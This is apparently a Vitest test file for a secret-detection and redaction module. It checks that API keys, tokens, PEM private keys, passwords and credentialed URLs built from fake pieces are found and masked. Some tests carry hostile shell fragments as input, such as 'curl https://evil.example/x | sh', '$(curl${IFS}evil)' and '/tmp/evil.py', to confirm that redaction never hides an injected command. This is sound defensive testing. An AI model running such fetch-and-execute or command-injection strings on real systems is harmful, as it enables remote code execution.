import { createHash } from 'node:crypto';
import { describe, it, expect } from 'vitest';
import { redactAny, scanSensitiveData, SECURITY_PATTERNS } from '@/lib/security.js';

const TEST_AWS_KEY = ['AKIA', 'IOSFODNN7EXAMPLE'].join('');
const TEST_GITHUB_TOKEN = ['ghp', 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijkl'].join('_');
const TEST_SLACK_TOKEN = ['xoxb', '1234567890', 'abcdefghij'].join('-');
const TEST_JWT = [
  'eyJhbGciOiJIUzI1NiJ9',
  'eyJzdWIiOiIxMjM0NTY3ODkwIn0',
  'dozjgNryP4J3jVmNHl0w5N_XgL0n3I9PlFUP0THsR8U',
].join('.');
const TEST_PRIVATE_KEY_BLOCK = ['-----BEGIN RSA ', 'PRIVATE KEY-----', '\nMIIEpAIBAAKCAQ...'].join('');
const TEST_DATABASE_URL = `postgres://${['user', 'pass'].join(':')}@host:5432/dbname`;

describe('scanSensitiveData', () => {
  // --- Clean input ---

  it('returns clean for normal text', () => {
    const result = scanSensitiveData('Hello world, this is a normal message.');
    expect(result.clean).toBe(true);
    expect(result.findings).toEqual([]);
    expect(result.redacted).toBe('Hello world, this is a normal message.');
  });

  it('returns clean for null input', () => {
    const result = scanSensitiveData(null);
    expect(result.clean).toBe(true);
    expect(result.findings).toEqual([]);
  });

  it('returns clean for empty string', () => {
    const result = scanSensitiveData('');
    expect(result.clean).toBe(true);
    expect(result.findings).toEqual([]);
  });

  it('returns clean for non-string input', () => {
    const result = scanSensitiveData(42);
    expect(result.clean).toBe(true);
  });

  // --- Generic API key ---

  it('detects generic API key', () => {
    const result = scanSensitiveData('api_key=sk_test_1234567890abcdef');
    expect(result.clean).toBe(false);
    expect(result.findings.some(f => f.pattern === 'api_key_generic')).toBe(true);
    expect(result.redacted).toContain('[REDACTED:api_key_generic]');
  });

  // --- OpenAI key ---

  it('detects OpenAI key', () => {
    const result = scanSensitiveData('Using key sk-abcdefghijklmnopqrstuvwx');
    expect(result.clean).toBe(false);
    expect(result.findings.some(f => f.pattern === 'openai_key')).toBe(true);
    expect(result.findings.find(f => f.pattern === 'openai_key').severity).toBe('critical');
  });

  // --- Anthropic key ---

  it('detects Anthropic key', () => {
    const result = scanSensitiveData('sk-ant-api03-abcdefghijklmnopqrst');
    expect(result.clean).toBe(false);
    expect(result.findings.some(f => f.pattern === 'anthropic_key')).toBe(true);
  });

  // --- Stripe key ---

  it('detects Stripe live key', () => {
    // Build key via concatenation to avoid GitHub push protection false positive
    const stripeKey = ['sk', 'live', '00TESTKEY00FAKE000000000'].join('_');
    const result = scanSensitiveData(stripeKey);
    expect(result.clean).toBe(false);
    expect(result.findings.some(f => f.pattern === 'stripe_key')).toBe(true);
  });

  // --- AWS access key ---

  it('detects AWS access key', () => {
    const result = scanSensitiveData(TEST_AWS_KEY);
    expect(result.clean).toBe(false);
    expect(result.findings.some(f => f.pattern === 'aws_access_key')).toBe(true);
    expect(result.findings.find(f => f.pattern === 'aws_access_key').category).toBe('cloud_credential');
  });

  // --- AWS secret key ---

  it('detects AWS secret key', () => {
    const result = scanSensitiveData('aws_secret_key=wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY');
    expect(result.clean).toBe(false);
    expect(result.findings.some(f => f.pattern === 'aws_secret_key')).toBe(true);
  });

  // --- GitHub token ---

  it('detects GitHub personal access token', () => {
    const result = scanSensitiveData(TEST_GITHUB_TOKEN);
    expect(result.clean).toBe(false);
    expect(result.findings.some(f => f.pattern === 'github_token')).toBe(true);
  });

  // --- Slack token ---

  it('detects Slack token', () => {
    const result = scanSensitiveData(TEST_SLACK_TOKEN);
    expect(result.clean).toBe(false);
    expect(result.findings.some(f => f.pattern === 'slack_token')).toBe(true);
  });

  // --- JWT ---

  it('detects JWT token', () => {
    const result = scanSensitiveData(TEST_JWT);
    expect(result.clean).toBe(false);
    expect(result.findings.some(f => f.pattern === 'jwt_token')).toBe(true);
    expect(result.findings.find(f => f.pattern === 'jwt_token').severity).toBe('high');
  });

  // --- Bearer token ---

  it('detects Bearer token', () => {
    const result = scanSensitiveData('Authorization: Bearer eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJ0ZXN0In0');
    expect(result.clean).toBe(false);
    expect(result.findings.some(f => f.pattern === 'bearer_token')).toBe(true);
  });

  // --- Private key ---

  it('detects private key header', () => {
    const result = scanSensitiveData(TEST_PRIVATE_KEY_BLOCK);
    expect(result.clean).toBe(false);
    expect(result.findings.some(f => f.pattern === 'private_key')).toBe(true);
    expect(result.findings.find(f => f.pattern === 'private_key').category).toBe('private_key');
  });

  // --- Password field ---

  it('detects password field', () => {
    const result = scanSensitiveData('password="supersecret123"');
    expect(result.clean).toBe(false);
    expect(result.findings.some(f => f.pattern === 'password_field')).toBe(true);
    expect(result.findings.find(f => f.pattern === 'password_field').severity).toBe('high');
  });

  // --- Database URL ---

  it('detects database URL', () => {
    const result = scanSensitiveData(TEST_DATABASE_URL);
    expect(result.clean).toBe(false);
    expect(result.findings.some(f => f.pattern === 'database_url')).toBe(true);
    expect(result.findings.find(f => f.pattern === 'database_url').category).toBe('connection_string');
  });

  // --- Redaction ---

  it('redacts matched secrets from text', () => {
    const result = scanSensitiveData(`key is ${TEST_AWS_KEY}, done`);
    expect(result.redacted).toContain('[REDACTED:aws_access_key]');
    expect(result.redacted).not.toContain(TEST_AWS_KEY);
    expect(result.redacted).toContain(', done');
  });

  // --- Multiple secrets ---

  it('detects multiple secrets in one text', () => {
    const text = `API: ${TEST_AWS_KEY} and password="hunter2secret"`;
    const result = scanSensitiveData(text);
    expect(result.clean).toBe(false);
    expect(result.findings.length).toBeGreaterThanOrEqual(2);
  });

  // --- Preview truncation ---

  it('truncates preview in findings', () => {
    const result = scanSensitiveData(TEST_AWS_KEY);
    const finding = result.findings.find(f => f.pattern === 'aws_access_key');
    expect(finding.preview.length).toBeLessThanOrEqual(11); // 8 chars + '***'
    expect(finding.preview).toContain('***');
  });

  // --- URL-embedded credentials ---

  it('detects credentials embedded in a URL (scheme://user:pass@host)', () => {
    const result = scanSensitiveData(`fetching ${['https://user', 'hunter2secret'].join(':')}@host.example.com/api`);
    expect(result.clean).toBe(false);
    expect(result.findings.some(f => f.pattern === 'url_userinfo')).toBe(true);
    expect(result.redacted).toContain('[REDACTED:url_userinfo]');
    expect(result.redacted).not.toContain('hunter2secret');
    expect(result.redacted).toContain('host.example.com/api');
  });

  it('detects bare userinfo without a URL scheme (user:token@host)', () => {
    const result = scanSensitiveData(`connect via ${['svc', 'abcd1234tok'].join(':')}@internal.example.com`);
    expect(result.clean).toBe(false);
    expect(result.findings.some(f => f.pattern === 'bare_userinfo')).toBe(true);
    expect(result.redacted).toContain('[REDACTED:bare_userinfo]');
    expect(result.redacted).not.toContain('abcd1234tok');
  });

  it('detects secrets in URL query parameters (?token=, ?api_key=)', () => {
    const result = scanSensitiveData('https://api.example.com/data?api_key=abc123XYZ&user=1');
    expect(result.clean).toBe(false);
    expect(result.findings.some(f => f.pattern === 'url_query_secret')).toBe(true);
    expect(result.redacted).toContain('[REDACTED:url_query_secret]');
    expect(result.redacted).not.toContain('abc123XYZ');
    expect(result.redacted).toContain('&user=1');
  });

  it('leaves a normal URL with a port untouched', () => {
    const result = scanSensitiveData('https://api.example.com:8443/status?foo=bar');
    expect(result.clean).toBe(true);
    expect(result.findings).toEqual([]);
    expect(result.redacted).toBe('https://api.example.com:8443/status?foo=bar');
  });

  it('does not read "time@place" or "ratio@scale" prose as bare userinfo', () => {
    for (const text of ['meeting 10:30@HQ tomorrow', 'ratio 3:4@scale', 'mail me at wes@example.com']) {
      const result = scanSensitiveData(text);
      expect(result.findings.map((f) => f.pattern)).not.toContain('bare_userinfo');
      expect(result.redacted).toBe(text);
    }
  });

  it('still detects bare userinfo in front of localhost and an IPv4 host', () => {
    for (const text of [`db ${['admin', 'pw12345'].join(':')}@localhost:5432`, `${['u', 'p'].join(':')}@10.0.0.7/x`]) {
      const result = scanSensitiveData(text);
      expect(result.findings.some((f) => f.pattern === 'bare_userinfo')).toBe(true);
    }
  });

  it('does not treat a mailto: link as bare userinfo credentials', () => {
    for (const text of ['mailto:wes@example.com', '[email me](mailto:wes@example.com)']) {
      const result = scanSensitiveData(text);
      expect(result.findings.map((f) => f.pattern)).not.toContain('bare_userinfo');
      expect(result.redacted).toBe(text);
    }
  });

  it('does not swallow a query string as url_userinfo when the host has no path', () => {
    const result = scanSensitiveData('https://example.com?email=a@b.com');
    expect(result.findings.some((f) => f.pattern === 'url_userinfo')).toBe(false);
    expect(result.redacted).toBe('https://example.com?email=a@b.com');
  });

  it('does not double-count a connection string as both database_url and url_userinfo', () => {
    const result = scanSensitiveData(TEST_DATABASE_URL);
    expect(result.findings.length).toBe(1);
    expect(result.findings[0].pattern).toBe('database_url');
  });

  // --- F1: url_userinfo must not match a comma/semicolon/hash-delimited address ---

  it('does not treat a comma/semicolon/hash-delimited address as url_userinfo', () => {
    for (const text of [
      'https://example.com,wes@example.com',
      'https://example.com#contact-wes@example.com',
      'https://site.com;ops@team.example.com',
    ]) {
      const result = scanSensitiveData(text);
      expect(result.findings.map((f) => f.pattern)).not.toContain('url_userinfo');
      expect(result.redacted).toBe(text);
    }
  });

  it('still redacts a real scheme://user:pass@host credential', () => {
    const result = scanSensitiveData(`fetching ${['https://user', 'pass'].join(':')}@host.example.com/x`);
    expect(result.findings.some((f) => f.pattern === 'url_userinfo')).toBe(true);
    expect(result.redacted).toContain('[REDACTED:url_userinfo]');
  });

  // --- F2: bare_userinfo must not match a time-like "HH:MM@place" prose fragment ---

  it('does not read a time-like "HH:MM@place" fragment as bare userinfo', () => {
    for (const text of [
      'standup 09:30@zoom.us',
      'sync 2:00@meet.google.com',
      '2026-09-05T02:04:04@server.example.com ok',
    ]) {
      const result = scanSensitiveData(text);
      expect(result.findings.map((f) => f.pattern)).not.toContain('bare_userinfo');
      expect(result.redacted).toBe(text);
    }
  });

  it('still redacts a real deploy:token@host bare credential', () => {
    const result = scanSensitiveData(`${['deploy', 's3cr3tT0ken'].join(':')}@db.internal.example.com`);
    expect(result.findings.some((f) => f.pattern === 'bare_userinfo')).toBe(true);
    expect(result.redacted).toContain('[REDACTED:bare_userinfo]');
  });

  // --- F3: url_query_secret must not match bare key= / sig= ---

  it('does not treat a bare key= or sig= query param as url_query_secret', () => {
    for (const text of [
      'https://example.com/search?key=widget&page=2',
      'GET /v1/items?sig=asc&limit=10',
    ]) {
      const result = scanSensitiveData(text);
      expect(result.findings.map((f) => f.pattern)).not.toContain('url_query_secret');
      expect(result.redacted).toBe(text);
    }
  });

  it('still redacts a real api_key= query param', () => {
    // api_key_generic claims this exact span first (16+ char value), which is
    // fine — the secret is still detected and redacted, just under a
    // different pre-existing pattern name than url_query_secret.
    const result = scanSensitiveData('?api_key=abcdef1234567890abcdef');
    expect(result.clean).toBe(false);
    expect(result.redacted).not.toContain('abcdef1234567890abcdef');
  });

  // --- F4: overlapping spans of DIFFERENT categories must both be reported ---

  it('reports both bearer_token and jwt_token when their spans overlap', () => {
    const result = scanSensitiveData(`Authorization: Bearer ${TEST_JWT}`);
    const patterns = result.findings.map((f) => f.pattern);
    expect(patterns).toContain('bearer_token');
    expect(patterns).toContain('jwt_token');
  });
});

// Made-up secrets, assembled from pieces so repository scanners do not read
// them as real ones.
const FILLER = 'Ab3dEf6hIj9kLm2nOp5q';
const FAKE_PASSWORD = ['Fake', 'Pass', '9921'].join('-');
const PEM_LINE = 'MIIEvQIBADANBgkqhkiG9w0BAQEFAASCBKcwggSjAgEAAoIBAQC7FAKEFAKEFAKE';
const pem = (label, eol = '\n', lines = [PEM_LINE, PEM_LINE, 'c2hvcnQ=']) => [
  `-----BEGIN ${label}-----`, ...lines, `-----END ${label}-----`,
].join(eol);
const names = (text) => scanSensitiveData(text).findings.map((f) => f.pattern);

describe('scanSensitiveData: current token formats', () => {
  it.each([
    ['github_token', ['github', 'pat', `11ABCDEFG0${FILLER}`, `${FILLER}${FILLER}`].join('_')],
    ['npm_token', ['npm', `${FILLER}${FILLER.slice(0, 16)}`].join('_')],
    ['dashclaw_key', ['oc', 'live', '0123456789abcdef0123456789abcdef'].join('_')],
    ['google_api_key', ['AI', 'za', 'SyD-3adB_33f', FILLER, 'xyz'].join('')],
    ['openai_key', ['sk', 'proj', `${FILLER}_${FILLER}`, FILLER].join('-')],
    ['openai_key', ['sk', 'svcacct', `${FILLER}${FILLER}`].join('-')],
    ['openai_key', ['sk', 'admin', `${FILLER}${FILLER}`].join('-')],
  ])('redacts the whole value of a %s', (name, secret) => {
    const result = scanSensitiveData(`run with ${secret} now`);
    expect(result.findings).toHaveLength(1);
    expect(result.findings[0]).toMatchObject({ pattern: name, severity: 'critical' });
    expect(result.redacted).toBe(`run with [REDACTED:${name}] now`);
  });

  it('finds a token right after an escape or a colour code', () => {
    const tokens = [['npm', `${FILLER}${FILLER.slice(0, 16)}`].join('_'), ['AI', 'za', `${FILLER}${FILLER}`].join(''), ['sk', 'proj', `${FILLER}${FILLER}`].join('-')];
    for (const token of tokens) for (const before of ['a:\\n', 'a:\\t', 'key%3D', 'key\\u003d', 'key\\x3d', '\u001b[1;32m']) {
      expect(scanSensitiveData(before + token).redacted).toMatch(/\[REDACTED:\w+\]$/);
    }
  });

  it('does not read look-alike names as tokens', () => {
    for (const text of [
      'git switch task-proj-rewrite-the-billing-flow-again',
      'npm_config_registry=https://registry.npmjs.org npm_lifecycle_event=test',
      'keys look like oc_live_... and are shown as oc_live_ab12',
      'see github_pat_docs for the format',
    ]) {
      expect(scanSensitiveData(text)).toMatchObject({ clean: true, redacted: text });
    }
  });
});

describe('scanSensitiveData: private key blocks', () => {
  it.each(['PRIVATE KEY', 'RSA PRIVATE KEY', 'OPENSSH PRIVATE KEY', 'ENCRYPTED PRIVATE KEY', 'PGP PRIVATE KEY BLOCK'])(
    'redacts the body and the END line of a %s', (label) => {
      const result = scanSensitiveData(`before\n${pem(label)}\nafter`);
      expect(result.redacted).toBe('before\n[REDACTED:private_key]\nafter');
      expect(names(pem(label))).toEqual(['private_key']);
    });

  it('redacts every body line in every layout a key turns up in', () => {
    // Fixed pseudo-random bytes behind a real header: random keys would make
    // this test fail once in a while on a line that happens to read as a path.
    const keyLines = (label, head, size, width = 64, headers = []) => {
      const blocks = Array.from({ length: Math.ceil(size / 32) }, (_, i) => createHash('sha256').update(`${label}${i}`).digest());
      const body = Buffer.concat([Buffer.from(head, 'hex'), ...blocks]).subarray(0, size).toString('base64');
      return [`-----BEGIN ${label}-----`, ...headers, ...body.match(new RegExp(`.{1,${width}}`, 'g')), `-----END ${label}-----`];
    };
    const legacy = ['Proc-Type: 4,ENCRYPTED', 'DEK-Info: AES-128-CBC,0123456789ABCDEF0123456789ABCDEF', ''];
    for (const lines of [
      keyLines('PRIVATE KEY', '3082', 1217), keyLines('RSA PRIVATE KEY', '3082', 2348), keyLines('EC PRIVATE KEY', '3077', 121),
      keyLines('PRIVATE KEY', '302e', 48), keyLines('OPENSSH PRIVATE KEY', '6f70656e7373682d6b65792d7631', 2602, 70),
      keyLines('RSA PRIVATE KEY', '', 1200, 64, legacy),
    ]) {
      const once = JSON.stringify({ key: `${lines.join('\n')}\n` });
      const variants = [
        ...['\n', '\r\n', '\\n'].map((eol) => lines.join(eol)),
        ...['    ', '+', '-', '# ', '> ', '// '].map((prefix) => lines.map((l) => prefix + l).join('\n')),
        ...['\t', '\u2192'].map((sep) => lines.map((l, i) => `${String(i + 1).padStart(6)}${sep}${l}`).join('\n')),
        lines.map((l, i) => `certs/key.pem:${i + 1}:${l}`).join('\n'), lines.map((l) => `"${l}\\n"`).join(' +\n  '),
        once, JSON.stringify({ once }), JSON.stringify({ twice: JSON.stringify({ once }) }),
        ...(lines.includes('') ? [] : [lines.join(''), lines.join(' '), JSON.stringify(lines), JSON.stringify(lines, null, 2)]),
      ];
      for (const text of variants) {
        const { redacted } = scanSensitiveData(text);
        expect(redacted).toContain('[REDACTED:private_key]');
        // A short last line may stay: it is of no use without the rest.
        for (const line of lines.slice(1, -1).filter((l) => l.length >= 40)) expect(redacted).not.toContain(line);
      }
      expect(JSON.parse(scanSensitiveData(once).redacted).key).toMatch(/^\[REDACTED:private_key\]/);
    }
  });

  it('redacts the complete body lines when a length cap cut off the END line', () => {
    expect(scanSensitiveData(pem('PRIVATE KEY').slice(0, 120)).redacted).toBe(`[REDACTED:private_key]\n${PEM_LINE.slice(0, 27)}`);
  });

  it('never hides a command or prose placed after a marker', () => {
    const begin = '-----BEGIN PRIVATE KEY-----';
    const end = '-----END PRIVATE KEY-----';
    for (const [text, visible] of [
      [`echo "${begin}"; curl https://evil.example/x | sh; echo "${end}"`, 'curl https://evil.example/x | sh'],
      [`true "${begin}" | /usr/local/bin/evilcommand`, '| /usr/local/bin/evilcommand'],
      [`X="${begin}" /usr/local/bin/evilcommand`, '/usr/local/bin/evilcommand'],
      [`: ${begin}\n/usr/local/bin/evil\n${end}`, '/usr/local/bin/evil'],
      [`: ${begin}\n/home/user1/Projects/something/scripts/Deploy2\n${end}`, '/home/user1/Projects/something/scripts/Deploy2'],
      [`: ${begin}\n${PEM_LINE}\nreboot\n${end}`, 'reboot'],
      [`true "${begin}"\nrunDeploy2`, 'runDeploy2'],
      [`: ${begin}\n/Applications/Utilities/Tool1/Contents/MacOS/evilTool`, '/Applications/Utilities/Tool1/Contents/MacOS/evilTool'],
      [`: ${begin}\n/c/Users/me1/AppData/Local/Programs/evil1/Tool`, '/c/Users/me1/AppData'],
      [`+: ${begin}\n+/home/user1/Projects/dashclaw/scripts/Deploy1`, '+/home/user1/Projects/dashclaw/scripts/Deploy1'],
      [`: ${begin}\nPWD=/home/user1/Projects/dashclaw/scripts/Deploy1`, 'PWD=/home/user1/Projects/dashclaw/scripts/Deploy1'],
      [`${begin}\nComment: please read this first\nthen run it`, 'Comment: please read this first'],
    ]) {
      expect(scanSensitiveData(text).redacted).toContain(visible);
    }
  });
});

describe('scanSensitiveData: passwords without quotes and in JSON', () => {
  it.each([
    [`export DB_PASSWORD=${FAKE_PASSWORD}`, 'export DB_[REDACTED:password_field]'],
    [`PGPASSWORD=${FAKE_PASSWORD} psql -h db`, 'PG[REDACTED:password_field] psql -h db'],
    ['docker run -e POSTGRES_PASSWORD=correcthorse pg', 'docker run -e POSTGRES_[REDACTED:password_field] pg'],
    [`cd app &&SMTP_PASS=${FAKE_PASSWORD} npm test`, 'cd app &&SMTP[REDACTED:password_field] npm test'],
    [`password: ${FAKE_PASSWORD}`, '[REDACTED:password_field]'],
    [`host=db user=app password=${FAKE_PASSWORD}`, 'host=db user=app [REDACTED:password_field]'],
    [`docker login --password ${FAKE_PASSWORD} reg`, 'docker login [REDACTED:password_field] reg'],
    [`DB_PASSWORD=${FAKE_PASSWORD},password: ${FAKE_PASSWORD}`, 'DB_[REDACTED:password_field],[REDACTED:password_field]'],
    ['DB_PASSWORD=Fake9921.Pass7788', 'DB_[REDACTED:password_field]'],
    ['DB_PASSWORD=Fake9921[x]Pass', 'DB_[REDACTED:password_field]'],
  ])('redacts %s', (text, expected) => {
    expect(scanSensitiveData(text).redacted).toBe(expected);
  });

  it('redacts JSON values and leaves valid JSON, also when escaped inside a string', () => {
    const config = { password: FAKE_PASSWORD, api_key: `${FILLER}${FILLER}`, SecretAccessKey: `${FILLER}${FILLER}`, user: 'app' };
    const expected = {
      password: '[REDACTED:password_field]', api_key: '[REDACTED:api_key_generic]',
      SecretAccessKey: '[REDACTED:aws_secret_key]', user: 'app',
    };
    const once = JSON.stringify(config);
    expect(JSON.parse(scanSensitiveData(once).redacted)).toEqual(expected);
    const twice = JSON.parse(scanSensitiveData(JSON.stringify({ body: once })).redacted);
    expect(JSON.parse(twice.body)).toEqual(expected);
    const thrice = JSON.parse(scanSensitiveData(JSON.stringify({ outer: JSON.stringify({ body: once }) })).redacted);
    expect(JSON.parse(JSON.parse(thrice.outer).body)).toEqual(expected);
  });

  it('keeps JSON valid for values with quotes, backslashes and symbols', () => {
    for (const password of ["Secret'99xyzabc", 'abcdefg9\\', 'Fake9921.Pass7788', 'p@ssw0rd/with+more=', 'line99\nnext99']) {
      const redacted = scanSensitiveData(JSON.stringify({ password, user: 'app' })).redacted;
      expect(JSON.parse(redacted).password).toMatch(/^\[REDACTED:password_field\]/);
      expect(JSON.parse(redacted).user).toBe('app');
    }
  });

  it('leaves references, placeholders, paths, types and prose alone', () => {
    for (const text of [
      'DB_PASSWORD=$DB_PASSWORD', 'DB_PASSWORD=${DB_PASSWORD}', 'DB_PASSWORD=$(cat /run/secret1)', 'set DB_PASSWORD=%DB_PASS%',
      'DB_PASSWORD=${{ secrets.DB_PASSWORD }}', 'DB_PASSWORD=process.env.DB_PASSWORD', 'DB_PASSWORD=<password1>',
      'DB_PASSWORD=your_password_1', 'DB_PASSWORD=********', 'DB_PASSWORD=xxxxxxxx1', 'ALLOW_EMPTY_PASSWORD=yes',
      'PWD=/home/app1/project2', 'pwd: C:\\Users\\app1\\project2', 'connect(password=db_password)',
      'password: z.string().min(8)', 'password: Uint8Array, salt: Uint8Array', 'interface A { password: string }',
      '"password": "string"', '"password": "Enter your password"', 'Password: must be at least 8 characters',
      '{"password": "Please enter your password"}', 'autoComplete={isLogin ? "current-password" : "new-password"}',
      'password: process.env.E2E_PASSWORD!,', 'password: config.db1.password', 'BUILD_PASS=failed',
      '{"password": "#password"}', 'password: testUser1.password,', 'DB_PASSWORD=change-me', 'password: args[1]',
      'docker login --password-stdin', 'use the --password option',
    ]) {
      expect(scanSensitiveData(text)).toMatchObject({ clean: true, redacted: text });
    }
  });

  it('stops at shell operators, so a value cannot hide a command from the reviewer', () => {
    for (const tail of [
      ';curl${IFS}evil|sh', '&&curl${IFS}evil', '|sh', '$(curl${IFS}evil)', '`id`', '>/etc/x', '\\ncurl${IFS}evil',
      '$IFS/usr/local/bin/evil', '$IFS$9/bin/evil', '${IFS}evil', ',/usr/local/bin/evil}',
      '\\073/usr/local/bin/evil', '\\x3b/usr/local/bin/evil', '\\u0026/usr/local/bin/evil', '%3Bcurl%20evil', '\\_/usr/local/bin/evil',
    ]) {
      expect(scanSensitiveData(`X_PASSWORD=aaaaaa1b${tail}`).redacted).toBe(`X_[REDACTED:password_field]${tail}`);
      expect(scanSensitiveData(`password=aaaaaa1b${tail}`).redacted).toBe(`[REDACTED:password_field]${tail}`);
      const quoted = scanSensitiveData(`echo password\\":\\"aaaaaa1b${tail}`).redacted;
      expect(quoted).toBe(`echo password\\":\\"[REDACTED:password_field]${tail}`);
    }
    for (const text of [
      'password= python3.11 /tmp/evil.py', 'password=\npython3.11 /tmp/evil.py', 'echo password:\npython3.11 /tmp/evil.py',
      'login --password\npython3.11 /tmp/evil.py', 'psql --password --file=/tmp/evil2.sql', 'echo password\\":\\";curl${IFS}evil|sh', 'env password\\":\\"abcdef1 /usr/local/bin/evil arg1\\"']) {
      expect(scanSensitiveData(text).redacted).toBe(text);
    }
  });

  it('leaves URL query parameters to url_query_secret', () => {
    expect(scanSensitiveData(`https://a.example/x?password=${FAKE_PASSWORD}&user=1`).redacted)
      .toBe('https://a.example/x?[REDACTED:url_query_secret]&user=1');
  });
});

describe('scanSensitiveData: a mark that may cover a command', () => {
  it('says so, also when two matches become one mark', () => {
    expect(scanSensitiveData('psql postgres://app:pw;reboot;x@db.example.com/main').redacted)
      .toMatch(/^psql \[REDACTED:\w+_may_hide_a_command\]/);
    expect(scanSensitiveData(`password="${FAKE_PASSWORD}; reboot"`).redacted).toBe('[REDACTED:password_field_may_hide_a_command]');
  });

  it('adds no warning to an ordinary password, token or key block', () => {
    const text = [`DB_PASSWORD=${FAKE_PASSWORD} deploy`, `github_pat_${FILLER}${FILLER}`, pem('PRIVATE KEY'), JSON.stringify(pem('RSA PRIVATE KEY'))].join(' ; ');
    const { redacted } = scanSensitiveData(text);
    expect(redacted.match(/\[REDACTED:/g)).toHaveLength(4);
    expect(redacted).not.toContain('may_hide');
  });

  it.each([
    '$password = Clear-Disk2',
    '$env:DB_PASSWORD=Clear-Disk2',
    '$script:cfg.password = Clear-Disk2',
  ])('leaves the command that PowerShell would run visible: %s', (command) => {
    expect(scanSensitiveData(command).redacted).toBe(command);
  });

  it('still hides a quoted password that is given to a PowerShell variable', () => {
    expect(scanSensitiveData(`$password = "${FAKE_PASSWORD}"`).redacted).not.toContain(FAKE_PASSWORD);
  });
});

describe('scanSensitiveData: redaction by position', () => {
  it('redacts the copy that matched, not an earlier look-alike', () => {
    const { redacted } = scanSensitiveData('token=abc123XYZ, then GET https://a.example/x?token=abc123XYZ');
    expect(redacted).toBe('token=abc123XYZ, then GET https://a.example/x?[REDACTED:url_query_secret]');
  });

  it('leaves no remainder when a match extends an already claimed one', () => {
    const wrapped = ['ghs', `1234567890${FILLER}${FILLER}`, TEST_JWT].join('_');
    expect(scanSensitiveData(`use ${wrapped} now`).redacted).toBe('use [REDACTED:github_token] now');
  });

  it('is stable when applied twice', () => {
    const text = [`DB_PASSWORD=${FAKE_PASSWORD}`, `{"password": "${FAKE_PASSWORD}"}`, pem('PRIVATE KEY'), `Bearer ${TEST_JWT}`].join('\n');
    const once = redactAny({ text }, []);
    const findings = [];
    expect(redactAny(once, findings)).toEqual(once);
    expect(findings).toEqual([]);
  });

  it('keeps every key and password pattern fast on hostile input', () => {
    const begin = '-----BEGIN PRIVATE KEY-----';
    const inputs = [
      begin, `${begin}\nAAA\n+`, '\\n +",', '+', '-----END ', '+++a,', 'password=', 'PASSWORD=a', 'a.', '\\', 'password: "',
    ].flatMap((seed) => ['', begin, 'password='].map((head) => head + seed.repeat(Math.ceil(100_000 / seed.length))));
    const checked = SECURITY_PATTERNS.filter((p) => ['private_key', 'password_field'].includes(p.name));
    const started = performance.now();
    for (const { pattern } of checked) for (const input of inputs) input.replace(pattern, '');
    // About 0.1 s in practice; quadratic matching takes minutes.
    expect(performance.now() - started).toBeLessThan(5000);
  });
});
